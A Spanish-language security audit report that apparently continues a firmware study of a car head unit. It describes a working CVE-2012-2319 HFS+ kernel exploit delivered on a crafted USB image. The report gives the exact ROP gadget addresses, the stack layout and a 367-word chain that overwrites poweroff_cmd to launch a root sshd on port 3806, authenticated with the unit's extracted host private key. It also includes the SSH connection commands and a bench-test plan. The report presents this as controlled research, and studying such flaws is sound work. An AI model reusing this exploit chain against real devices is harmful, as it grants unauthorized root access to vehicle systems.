# HFS+ CVE-2012-2319 → ROP → `sshd` root en 3806

**Fecha:** 2026-12-24 (America/Guatemala)  
**Continuación de:** [INFORME_AUDITORIA_FS_KERNEL_2026-12-24.md](INFORME_AUDITORIA_FS_KERNEL_2026-12-24.md)  
**Ámbito:** sólo `experiments/kernel_fs_audit_2026-12-24/`; sin unidad, sin hardware, sin modificar firmware.

## 0. Veredicto

**CONSTRUIDA Y VALIDADA A NIVEL DE INSTRUCCIONES (Unicorn ARM):** la imagen
`poc/hfsplus_cve2012_2319_rop_sshd.img` contiene un registro de catálogo HFS+
que desborda la pila de `hfsplus_readdir`, toma el PC guardado, ejecuta una
cadena ROP de gadgets del **kernel exacto** y:

1. escribe `poweroff_cmd` (`0x8056e574`) con
   `/usr/sbin/sshd -p 3806 -o PidFile=/tmp/sshd3806.pid -o AuthorizedKeysFile=/etc/ssh/ssh_host_rsa_key.pub -o StrictModes=no -o UsePAM=no -o PermitRootLogin=yes`
   (157 bytes + NUL; caben en 256);
2. llama a `orderly_poweroff(0)` (`0x80057eb8`), que en 3.1.10 hace
   `argv_split(poweroff_cmd)` y `call_usermodehelper(..., UMH_NO_WAIT)`;
   no apaga la máquina si `force=0`;
3. llama a `do_exit(0)` (`0x80049d54`) para terminar la tarea actual tras
   encolar el helper.

El helper de kernel corre con credenciales root y lanza `sshd` en **TCP 3806**
con autenticación de root por la **clave pública de host ya presente en EVFS**.
El atacante usa la clave privada de host ya extraída de EVFS como identidad de
cliente. No se escribe `/etc`, no se modifica la eMMC/NAND y no se incrusta
ninguna clave nueva en la imagen.

**NO DEMOSTRADO EN KERNEL REAL:** no hay `qemu-system-arm` ni HFS+ en el WSL
disponible. Unicorn ejecuta instrucciones y bytes reales del kernel/módulo, pero
**haría stubs** de `orderly_poweroff` (no ejecuta `argv_split` ni
`call_usermodehelper`), y no se emuló completo el camino previo
`hfsplus_uni2asc → filldir → hfs_find_exit` (revisado contra código exacto).
`sshd` no se probó escuchando, ni autenticación, ni firewall/privsep reales.
La cadena está lista para la prueba de banco; **ningún root ni SSH fue obtenido
en esta sesión**.

---

## 1. Direcciones fijas y layout exacto

Extraídas de `evidence/vmlinux.elf` (reconstruido con kallsyms del kernel exacto;
base fija `0x80008000`, `CONFIG_VMSPLIT_2G=y`, sin KASLR) y del `.text` de
`hfsplus.ko`. **Ningún gadget ni objetivo usa una dirección de `hfsplus.ko`**:
la base de carga del módulo no importa; sólo el epílogo relativo del módulo
(que ya está ejecutándose) y direcciones fijas de vmlinux.

| Uso | Dirección | Fuente |
|---|---:|---|
| `POP {r0,r4,pc}` | `0x801ae1a8` | gadget en `.text` de vmlinux |
| `POP {r1,pc}` | `0x801ae074` | idem |
| `STR r0,[r1] ; POP {r4,r5,r6,pc}` | `0x802b733c` | idem |
| `POP {r3,pc}` | `0x80008930` | idem |
| `BLX r3 ; POP {r3,pc}` | `0x80012bf4` | idem; el `blx` fija LR=0x80012bf8 |
| `orderly_poweroff` | `0x80057eb8` | texto, exportado; `nm`/objdump |
| `do_exit` | `0x80049d54` | texto, exportado |
| `poweroff_cmd[256]` | `0x8056e574` | literal `movw/movt r1,#0xe574/#0x8056` en `orderly_poweroff`; string inicial `/sbin/poweroff` en ese VA |
| fake `hfsplus_cat_key` | `0x8053801c` | bytes en `.kernel`: `key.parent=00 00 00 02`, `nodeName.length=00 00`; usado por `hfsplus_uni2asc` |
| fake `hfs_btree` para cleanup | `0x8056efb4` = `module_mutex(0x8056eff0)-0x3c` | `hfsplus_find_exit` hace `mutex_unlock(fd.tree+0x3c)`; `module_mutex` vía `__ksymtab_module_mutex` |

`hfsplus_find_exit(fd)` en el módulo es:

```c
hfs_bnode_put(fd->bnode);       // fd.bnode = 0  -> no-op
kfree(fd->search_key);          // fd.search_key = 0 -> kfree(NULL)
mutex_unlock(fd->tree + 0x3c);  // apunta a module_mutex
```

El `mutex_unlock` de ARMv6+ sobre un mutex **no bloqueado** (count=1) no es el
fastpath normal: incrementa a 2 y llama al slowpath; con `DEBUG_MUTEXES`,
`DEBUG_LOCK_ALLOC`, `PROVE_LOCKING` desactivados y lista de espera vacía, el
slowpath lo deja en count=1 sin tocar la lista. Se eligió
`module_mutex` porque está libre tras cargar `hfsplus.ko`. Queda como **riesgo a
verificar** si en el momento exacto hay otro module load; no se ha probado.

### 1.1 Frame de `hfsplus_readdir` (módulo, `0x14a64`)

```
E = &entry = sp_readdir + 40
E..E+519       hfsplus_cat_entry entry            (520 B)
E+520..E+775   strbuf[256]
E+776..E+811   struct hfs_find_data
  +776 search_key      +780 key          +784 tree       +788 bnode
  +792 record          +796 keyoffset    +800 keylength  +804 entryoffset
  +808 entrylength
E+820..E+848   saved r4,r5,r6,r7,r8,r9,sl,fp      (pop del epílogo)
E+852..E+855   saved LR → PC
E+856...       pila controlada; SP=E+856 justo tras `pop {r4,…,pc}`
```

La copia vulnerable es `hfs_bnode_read(fd.bnode, &entry, fd.entryoffset,
fd.entrylength)`: `entrylength` es `len - keylen` de la tabla de offsets del
nodo B-tree (u16). El PoC fija `entrylength=2324`; la copia comienza en `E` y
escribe:
- `E+776..E+811`: `fd` forjado (el propio `str` que usa la copia ya está en
  registros, por lo que se puede sobrescribir `fd.entrylength` a `256` para
  pasar el check posterior `>=248` de `HFSPLUS_FILE`);
- `E+820..E+851`: r4..fp;
- `E+852`: PC=`POP {r0,r4,pc}`;
- `E+856..E+2323`: 367 words de cadena (2324 bytes justos de data).

**Disparo:** raíz con `valence=1` → `inode->i_size=3`; el thread raíz
(`entrylength=26`) se mantiene normal para que `mount` y `hfsplus_iget(2)` no
fallen. `readdir` sobre la raíz: `.` → thread `..` → `hfs_brec_goto(+1)` alcanza
el registro 2 (`a.mp3`, FILE, `entrylength=2324`) → overflow. El detalle está en
el informe primario §4.4.

## 2. La cadena ROP

### 2.1 Patrón de escritura de 4 bytes

Cada trozo de 4 bytes de `poweroff_cmd` se escribe con **9 words**:

```
[valor][junk r4][POP_R1_PC][dirección][STR_POP][junk r4][junk r5][junk r6][POP_R0_R4_PC]
```

Secuencia: `POP {r0,r4,pc}` carga r0=valor, r4=junk, salta a `POP {r1,pc}`;
ese carga r1=dirección; salta a `STR r0,[r1]; POP {r4,r5,r6,pc}`;
ese escribe y salta al siguiente `POP {r0,r4,pc}`. La dirección avanza +4 por
trozo; los últimos 3 bytes se rellenan con NUL para terminar la cadena C.

### 2.2 Cola

A partir de `E+2296` (word 360):

```
+0    0x00000000   r0 = 0        (force=false)
+4    0x00000000   junk r4
+8    0x80008930   POP {r3,pc}
+12   0x80057eb8   r3 = orderly_poweroff
+16   0x80012bf4   BLX r3; POP {r3,pc}   → LR=0x80012bf8
+20   0x00000000   junk r3
+24   0x80049d54   PC = do_exit; r0 = retorno de orderly_poweroff
```

`orderly_poweroff` recibe `r0=0`; `BLX r3` fija LR al retorno dentro del gadget;
cuando `orderly_poweroff` vuelve a `0x80012bf8`, `POP {r3,pc}` extrae `do_exit`
de la pila y entra en `do_exit` con r0=0 (retorno de `orderly_poweroff`). No
hace falta fijar LR a mano (no hay gadget ARM `pop {…,lr,pc}` en este kernel).

La cadena completa, con offset dentro de `entry`, valor y significado por word,
está en `evidence/hfsplus_rop_chain.tsv` (367 filas). El script reproducible es
`scripts/build_hfsplus_rop.py`; parámetros en `evidence/hfsplus_rop_meta.json`.

### 2.3 Por qué `orderly_poweroff` y no `commit_creds`/`modprobe_path`

- `commit_creds(prepare_kernel_cred(0))` sólo daría root a `bullet`; además
  habría que encadenar dos llamadas, manejar el retorno y persistir/cambiar de
  contexto. No se necesita: el helper de kernel ya es root.
- `modprobe_path`: habría que escribir el path y **disparar** después una carga
  de módulo; con `do_exit` inmediato no hay disparador. `orderly_poweroff(0)` ya
  toma un string de comando de longitud fija, lo parte con `argv_split` y llama
  a `call_usermodehelper`. Es una única llamada de un argumento.
- `orderly_poweroff(0)` no apaga: en 3.1.10 `kernel/sys.c` sólo llama
  `kernel_power_off()` si `ret && force`; con `force=0` y
  `call_usermodehelper_exec(..., UMH_NO_WAIT)`, no hay apagado. El nombre es
  engañoso pero la semántica está en `sources/linux-3.1.10/kernel/sys.c:1873-1913`.
- Se usa el `orderly_poweroff` **exportado**; no se necesita el símbolo de
  datos `poweroff_cmd` en kallsyms (no está por `KALLSYMS_ALL=n`): el propio
  `orderly_poweroff` lo referencia con `movw/movt r1,#0xe574/#0x8056`, y de ahí
  sale `0x8056e574` (verificado con objdump).

## 3. Comando y autenticación root

### 3.1 Cadena de 157 bytes

```
/usr/sbin/sshd -p 3806 -o PidFile=/tmp/sshd3806.pid -o AuthorizedKeysFile=/etc/ssh/ssh_host_rsa_key.pub -o StrictModes=no -o UsePAM=no -o PermitRootLogin=yes
```

`poweroff_cmd` es `char[256]`; 157+NUL cabe. `argv_split` la parte por espacios
en:

```
argv[0]  /usr/sbin/sshd
argv[1]  -p
argv[2]  3806
argv[3]  -o
argv[4]  PidFile=/tmp/sshd3806.pid
argv[5]  -o
argv[6]  AuthorizedKeysFile=/etc/ssh/ssh_host_rsa_key.pub
argv[7]  -o
argv[8]  StrictModes=no
argv[9]  -o
argv[10] UsePAM=no
argv[11] -o
argv[12] PermitRootLogin=yes
```

`orderly_poweroff` pasa `envp = { "HOME=/", "PATH=/sbin:/bin:/usr/sbin:/usr/bin", NULL }`,
suficiente para resolver `/usr/sbin/sshd` directamente.

### 3.2 De dónde sale la clave root

EVFS contiene el par de host RSA (`etc/ssh/ssh_host_rsa_key`, modo `0600` root,
1675 B; `ssh_host_rsa_key.pub`, `0644` root, 393 B). Se copió fuera de línea a
`poc/ssh_host_rsa_key(.pub)`; es material propio del firmware, no una clave
nueva. La orden lo convierte en `AuthorizedKeysFile` para **root**; el cliente
usa la clave privada de host como identidad. Por eso no hace falta escribir
`/root/.ssh/authorized_keys` ni modificar `/etc`.

- `sshd_config` base: `PasswordAuthentication yes`,
  `ChallengeResponseAuthentication no`, `UsePAM yes`, sin `Port`/`PermitRootLogin`
  explícitos (véase `evidence/firmware_snippets/`; el archivo exacto está en
  `ENTRYNAV_2016/.../entrynav_evfs_flat_01/regular_files/file_03575.bin`).
  Nuestras opciones sobrescriben puerto, PAM, root login y ubicación de
  authorized_keys.
- El `sshd` exacto es **OpenSSH 5.2p1**, que admite `AuthorizedKeysFile`
  absoluto, `-p`, `-o PermitRootLogin=yes`, `-o UsePAM=no`,
  `-o StrictModes=no`, `-o PidFile=...`.
- Prueba de sintaxis con el binario ARM real bajo `qemu-arm-static` y el
  sysroot EVFS existente: `sshd -V` no existe; `sshd -t` con estas opciones
  avanzó más allá de todo el parseo y se detuvo únicamente en
  `Missing privilege separation directory: /var/empty/sshd` del **anfitrión
  WSL** (no hay ese directorio en el host; no es el firmware). En la unidad, la
  estructura de fábrica `var.tar.lzma` trae `var/empty/sshd` modo `0711` según
  `docs/92_ssh_enet_008_verified_chain.md` §4; es **inferido/prerrequisito**, no
  observado en runtime durante esta ronda. Log:
  `evidence/sshd_userns_validation.txt` (con key temporal en tmpfs y
  `-h`; evita el falso fallo de permisos de drvfs).
- **Firewall:** en modo field, `fw-field-mode-v4` acepta `tcp/3806` en `eth0`
  (`docs/92_ssh_enet_008_verified_chain.md`, §2; el mismo informe señala que
  `debug` abre 22 en eth0/usbDLink0 y que `hyb` repite 3804/3806 en
  `usbDLink0`). Por tanto el 3806 está pensado para **eth0**; si la prueba usa
  un dongle USB en `usbDLink0`, habrá que verificar la regla activa o usar
  `hyb`/`debug` y otra estrategia. No se modificó el firewall.
- `/var` es un montaje ext4 aparte; `/tmp` es tmpfs. `PidFile` se elige en
  `/tmp` para no depender de `/run` ni de permisos de `/var`.

### 3.3 Cómo conectar (cuando exista banco)

```bash
cp poc/ssh_host_rsa_key ~/.ssh/entrynav_host_id
chmod 600 ~/.ssh/entrynav_host_id
ssh -i ~/.ssh/entrynav_host_id -p 3806 \
    -o HostKeyAlgorithms=+ssh-rsa \
    -o PubkeyAcceptedAlgorithms=+ssh-rsa \
    -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
    root@<IP_DE_LA_HU>
```

La clave es RSA antigua (OpenSSH 5.2); los clientes actuales pueden requerir
las dos opciones `+ssh-rsa` indicadas. `ssh_host_rsa_key.pub` servirá también
como host key del servidor; si el cliente la conoce, el host key será la misma
clave (autorreferencia).

## 4. Validación Unicorn

`scripts/validate_rop_unicorn.py` + `evidence/rop_unicorn_validation.txt`:

- mapea el primer LOAD del `vmlinux.elf` reconstruido en `0x80008000`;
- mapea `.text` real de `hfsplus.ko` en `0x90000000` y arranca en el epílogo real
  `hfsplus_readdir+0x38` (`0x4a9c`), con `SP=E-40`, `r6=0`;
- copia al stack exactamente los 2324 bytes del registro de la imagen y deja que
  el epílogo haga `pop {r4,…,pc}`; ejecuta los gadgets reales desde vmlinux;
- **sustituye** `orderly_poweroff` por `mov r0,#0; bx lr` (simula que encoló el
  helper con éxito) y **detiene** al alcanzar `do_exit`.

Resultado (`RESULT: PASS`, 170 instrucciones, sin accesos inválidos):
`poweroff_cmd` quedó exactamente con el comando+NUL; la llamada registrada fue
`orderly_poweroff(r0=0, LR=0x80012bf8, SP=0x9100890c)`; `do_exit` se alcanzó con
`r0=0` y `SP=0x91008914`.

**Límites de esta validación:** no se ejecutaron `argv_split`,
`call_usermodehelper`, `hfsplus_uni2asc`, `filldir` ni `hfs_find_exit` reales; el
camino de entrada al overflow (mount/readdir) es estático contra el código; la
prueba no sustituye un arranque del kernel ARM. En particular:
- `fd.key=0x8053801c` debe hacer que `hfsplus_uni2asc` vea length 0; los bytes
  del hueco son `00 00 00 02 00 00 ...` (parent=2, len=0) y se verificaron en
  `vmlinux.elf`.
- Si `filldir` con `namelen=0` devolviera error, el código entra en la rama de
  `rd` y hace `memcpy(&rd->key, fd.key, 518)` desde `0x8053801c`; sigue siendo
  una dirección mapeada y el flujo sale igualmente a `hfs_find_exit`.
- `hfs_find_exit` se ejecuta antes del ROP; sus tres llamadas se diseñaron para
  punteros NULL y `module_mutex`. No se emuló el slowpath de `mutex_unlock`;
  véase §1 y §6.

## 5. Imágenes USB

| Archivo | Tamaño | SHA-256 | Uso |
|---|---:|---|---|
| `poc/hfsplus_cve2012_2319_rop_sshd.img` | 8 MiB | `d3b8ce23d84a98a57c8371b5343f96dff919e232262f2d87f57637c64f6ab421` | volumen HFS+ puro; contenido del sistema de archivos |
| `poc/usb_hfsplus_cve2012_2319_rop_sshd.img` | 9 MiB | `bf1df75ff8d509882da6515525573db0e8ea6e51bb24a7dc8ffb02415210a251` | **imagen USB final**: MBR + una partición |
| `poc/ssh_host_rsa_key`, `.pub` | 1675 / 393 B | `sha256sum poc/ssh_host_rsa_key*` | material de identidad ya presente en EVFS; no va dentro de la imagen |
| `poc/hfsplus_base.img` | 8 MiB | `019574dfc763c792c0ea1b9631b829e0d6367425fe9fcddd1f68d449465818cd` | base HFS+ limpia de hfsprogs |

El wrapper (`scripts/wrap_hfsplus_usb.py`) crea un MBR DOS con una partición
tipo `0xaf` (Apple HFS/HFS+), LBA inicial 2048, 16384 sectores. Comprobado con
`sfdisk -d` y `blkid`:

```
label: dos
device: usb_hfsplus_cve2012_2319_rop_sshd.img
...img1 : start=2048, size=16384, type=af
# blkid sobre la partición (copia de dd):
ID_FS_TYPE=hfsplus
ID_FS_LABEL=ENTRYNAV
ID_FS_FSBLOCKSIZE=4096
ID_FS_UUID=[UUID-REDACTED]
```

La extracción HFS+ incluye a la vez la raíz y el registro malicioso; conserva
un hilo válido para que `hfsplus_iget(2)` funcione. `fsck.hfsplus -n` la marca
como inválida (`Invalid file record length (4,1)`), que es el efecto buscado:
`fsck` no se ejecuta en el montaje; `mount`/`readdir` no validan esa longitud.
El `blkid` del firmware (2.15.1) reconoce `hfsplus` por etiqueta/estructura; la
evidencia previa de blkid HFS+ está en la nota 33. (`ID_FS_TYPE=hfsplus` es lo
que `ceconn` usará para elegir la rama `hfs/hfsplus` y montar `0x40b`.)

**Uso previsto en banco (no ejecutado):** escribir la imagen de 9 MiB a un
pendrive de laboratorio (no a la eMMC ni a un USB de uso personal con datos),
insertarlo en la HU con `MOUNT_READONLY=YES`, esperar al evento de montaje y al
crawl de `bullet` (usuario `media`), y comprobar si se crea `sshd` en 3806.

## 6. Riesgos y bloqueos exactos

**Riesgos/incertidumbres, por orden:**

1. **Camino real Mount→readdir:** no ejecutado. El montaje debe aceptar la
   imagen; `hfs_btree_open`/`hfsplus_fill_super` sólo miran cabeceras y el
   thread raíz; la longitud corrupta del fichero se toca en `readdir`. Si
   `blkid`/udev no produce `ID_FS_TYPE=hfsplus` por la anomalía, `ceconn` no
   montará. El hash/`blkid` actual sí ve `hfsplus`.
2. **Limpieza previa al ROP:** `hfs_find_exit` opera sobre `fd` sobrescrito.
   `hfs_bnode_put(NULL)` y `kfree(NULL)` están verificados en código; el
   `mutex_unlock(module_mutex)` desbloqueado no es el uso canónico, pero el
   fastpath ARM y el slowpath sin depuración deberían dejar count=1. Si
   `module_mutex` estuviera tomado justo entonces o el slowpath tiene una
   hipótesis distinta, el primer fallo será aquí — **no en el ROP**, que ya está
   validado.
3. **Objetos que faltan en la emulación:** `hfsplus_uni2asc`→`filldir`→
   `hfs_find_exit` no corrieron en Unicorn; se basan en el `hfs_find_data`
   sintético y en el código revisado. Se puede validar con un QEMU kernel ARM
   3.1.10 o en banco con consola de recuperación.
4. **`orderly_poweroff`:**
   - `argv_split` con `GFP_ATOMIC` podría fallar por memoria; en ese caso no
     hay `sshd` y se entrará igualmente en `do_exit` (no hay apagado porque
     `force=0`).
   - `call_usermodehelper_setup`/`exec` podría fallar; no se ha observado en
     este firmware. El helper puede estar deshabilitado (`usermodehelper_disabled`)
     durante suspensión; no es el estado de arranque normal.
   - El helper es **asíncrono** (`UMH_NO_WAIT`): `do_exit` puede ocurrir antes
     de que el workqueue arranque `sshd`; no debe impedir que el helper se
     ejecute, pero no se probó.
5. **`sshd`:**
   - requiere `/var/empty/sshd` (0711 root) en runtime. El `var.tar.lzma` de
     fábrica lo incluye (`docs/92` §4); no está en EVFS porque `/var` es un
     montaje ext4 aparte. Si `/var` está corrupto o no monta, `sshd` saldrá con
     `Missing privilege separation directory`.
   - `sshd` puede fallar si `sshd` user/dir/privsep o el socket 3806 está
     ocupado. `EQ_tool` normalmente no escucha 3806 (sólo si se arranca), pero
     si `EQ_downloader` estuviera activo, el bind fallará.
   - La auth usa `AuthorizedKeysFile=/etc/ssh/ssh_host_rsa_key.pub` y
     `StrictModes=no`. Es una clave RSA de 2048 bits; los clientes modernos
     necesitan `HostKeyAlgorithms=+ssh-rsa` y `PubkeyAcceptedAlgorithms=+ssh-rsa`.
   - **Firewall:** 3806 está ACCEPT en `eth0` en field; en `usbDLink0` no consta
     en field (sí en hyb/debug según docs). Prueba de conectividad pendiente.
6. **Efectos laterales:** el hilo `bullet` (media) muere con `do_exit`; el
   `hfs_btree.tree_lock` **real** queda tomado porque `hfs_find_exit` desbloqueó
   `module_mutex` en su lugar. El HFS+ montado queda inservible en ese arranque;
   cualquier acceso posterior puede bloquear un proceso. **No usar la unidad
   para más operaciones en ese arranque; reiniciar.** El montaje es RO, no se
   escribe en el USB ni en la eMMC/NAND, y no hay persistencia: tras reiniciar
   desaparecen `sshd` y el daemon; el bug sigue en firmware hasta parchear.
7. **Coincidencia de build:** las direcciones fijas son para el kernel exacto
   `3.1.10-WR3.0.2ax_standard` de `main_kernel_decoded_image.bin` y el
   `hfsplus.ko` del AppFS estudiado. Si la unidad ejecuta otro build (p. ej.
   `130.026` frente a `130.008`), hay que rehacer kallsyms/ELF y la tabla de
   direcciones; no es un exploit portátil entre variantes.
8. **No se tocó el firmware original, ni la unidad, ni se ejecutó nada en
   hardware.**

## 7. Próxima prueba de banco y criterio de éxito

1. **Antes:** respaldo/recuperación validada, unidad de banco con acceso a
   consola y modo de recuperación; no en vehículo. Verificar `3.1.10-WR3.0.2ax_standard`
   con `uname -a`/hash del kernel si se controla el banco. Comprobar que el
   perfil de firewall activo acepta 3806 en la interfaz que se usará (eth0).
2. Escribir `poc/usb_hfsplus_cve2012_2319_rop_sshd.img` a un pendrive de banco,
   insertarlo en la HU con `MOUNT_READONLY=YES` y `bullet` activo.
3. Buscar en consola/oops el epílogo y, si no hay consola, comprobar
   `ss -ltnp` (si se puede) o SYN a 3806 desde el cliente.
4. Probar SSH con la clave privada de host en `poc/ssh_host_rsa_key` y las
   opciones `+ssh-rsa`; si entra, ejecutar `id` (esperado `uid=0(root)`),
   `cat /proc/mounts` (confirmar HFS+ RO flags) y `ss -ltnp`.
5. Si el ROP llega pero `sshd` no arranca, revisar `/var/empty/sshd`, firewall,
   `PidFile` y syslog; si el kernel hace oops antes de `do_exit`, recoger PC/LR
   y comparar con `0x801ae1a8`/`0x80012bf4`.
6. Tras la prueba: reiniciar; el daemon y el mount no persisten; confirmar que
   la eMMC/USB no cambiaron y que la unidad vuelve al estado de fábrica.

**Fallback si 3806 no es alcanzable por la interfaz:** probar la misma cadena
con `poweroff_cmd` = `/bin/debug_mode_manager start` (corta; abre firewall
debug; pero no autoriza root por clave), o diseñar una variante `orderly_poweroff`
con `/bin/sh -c …` que añada una regla de firewall y arranque `sshd`; esto
requiere alargar el comando o usar dos llamadas y **no está construido**.

## 8. Artefactos

- `poc/hfsplus_cve2012_2319_rop_sshd.img` (raw HFS+, 8 MiB),
  `poc/usb_hfsplus_cve2012_2319_rop_sshd.img` (MBR+p1, 9 MiB).
- `poc/ssh_host_rsa_key`, `poc/ssh_host_rsa_key.pub` (material EVFS; no incrustado).
- `scripts/build_hfsplus_rop.py` (generador reproducible; SHA de la imagen en
  `evidence/hfsplus_rop_layout.txt` y meta en `evidence/hfsplus_rop_meta.json`).
- `scripts/validate_rop_unicorn.py` + `evidence/rop_unicorn_validation.txt`.
- `evidence/hfsplus_rop_chain.tsv` (367 words), `evidence/hfsplus_rop_layout.txt`,
  `evidence/usb_wrap_build.txt`.
- `scripts/wrap_hfsplus_usb.py`, `scripts/inspect_gadgets.py`,
  `scripts/find_lr_gadgets.py`, `scripts/run_ropgadget.py`.
- `evidence/sshd_userns_validation.txt` (parseo de `sshd -t` real):
  `Missing privilege separation directory: /var/empty/sshd` sólo en host WSL;
  `evidence/sshd_memfd_validation.txt` (intento previo, sin clave válida por
  permisos/drvfs; no usar como prueba de opciones).
- Informe primario: `INFORME_AUDITORIA_FS_KERNEL_2026-12-24.md`.

**Estado de procesos:** todos los jobs de la sesión terminaron; no quedaron
procesos propios ni montajes temporales (los `tmpfs` de prueba viven sólo en
namespaces que el script cerró). Todo artefacto nuevo quedó bajo
`experiments/kernel_fs_audit_2026-12-24/`.
